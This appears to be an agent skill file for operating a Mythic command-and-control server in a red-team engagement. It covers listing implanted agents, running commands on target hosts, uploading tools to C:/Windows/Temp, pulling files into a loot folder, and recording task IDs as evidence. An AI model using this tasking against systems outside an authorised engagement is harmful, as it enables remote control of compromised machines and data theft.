---
name: c2-mythic
description: Invoke when the operation runs on a Mythic server and you need agents, tasking or file transfer from this box.
---

# Mythic client

Use Mythic when the operation is shared: several operators, payload types and C2
profiles already registered, callbacks tracked in one UI, and the report needs
task IDs rather than a shell transcript. For a single-host session with no
server behind it, `c2-sliver` is leaner; for bare reachability, `pivot-c2`.

Client lives at `deploy/c2/mythic.sh`. It needs a Mythic API token with write
scope (Settings → API Tokens); it is a bearer credential, keep it out of facts.

## Setup

```
export MYTHIC_URL=https://mythic.example:7443 MYTHIC_TOKEN=mtk_...
deploy/c2/mythic.sh agents
```

Self-signed lab servers work by default (`-k`); `MYTHIC_INSECURE=0` enforces
verification. `MYTHIC_TASK_TIMEOUT` (default 180 s) bounds task polling.

## Agents

- Name is `<host>-<yyyymmdd>`, allocated on first sight under `$C2_HOME`; a
  display ID also works.
- `use <name>` pins the current target; later calls may omit it.
- Kill date is the name's date plus `C2_TTL_DAYS` (default 7); `agents` prints it
  and warns when overdue. Mythic exposes no REST kill — kill in the UI (`exit`
  or payload-specific) and drop the name file only when the callback is gone.

```
deploy/c2/mythic.sh agents
deploy/c2/mythic.sh use web01-20261101
deploy/c2/mythic.sh task -- whoami
deploy/c2/mythic.sh upload . ./tool.exe C:/Windows/Temp/tool.exe
deploy/c2/mythic.sh download . C:/Windows/Temp/out.txt
```

## Tasking

`task <agent> -- <command> [params...]` creates the task and waits for the
result. It prints stdout/stderr and the task id on stderr — quote the id in the
fact; it is the only handle the report can cite later.

`task` only passes `command` and a single `params` string. A command needing its
own flag order takes the params quoted as one argument.

Uploads send the bytes first and task `upload` with the returned file UUID; the
remote path defaults to the local basename. Downloads task `download`, poll, then
fetch the produced file to `./loot/<host>/` and print its SHA-256.

Exit status is meaningful: non-zero means transport, auth, rejected task, agent
error or timeout. A timed-out task may still complete on the agent — check the UI
before re-tasking, or the host runs the command twice.

## Evidence

- Task id + command + params in the fact; the UI keeps stdout under that id.
- Downloaded file path and hash from `download`; keep the file, cite the hash.
- Note payload, C2 profile and callback display ID of the agent used — Mythic
  reports are unreadable without them.
- `upload` changes the target: record local path, remote path, and that it is
  Mythic-sourced, so cleanup lists the right artefact.
